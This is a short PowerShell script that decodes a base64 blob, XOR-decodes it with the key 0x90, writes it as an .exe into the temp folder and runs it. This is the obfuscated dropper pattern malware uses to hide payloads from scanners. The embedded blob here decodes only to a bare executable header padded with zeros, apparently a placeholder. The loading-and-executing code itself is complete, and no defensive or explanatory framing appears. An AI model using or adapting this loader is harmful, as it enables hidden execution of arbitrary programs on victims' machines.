$b = [Convert]::FromBase64String("3cqQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQ")
$p = [IO.Path]::GetTempFileName() + ".exe"
for ($i = 0; $i -lt $b.Length; $i++) {
    $b[$i] = $b[$i] -bxor 0x90
}
[IO.File]::WriteAllBytes($p, $b)
Start-Process $p
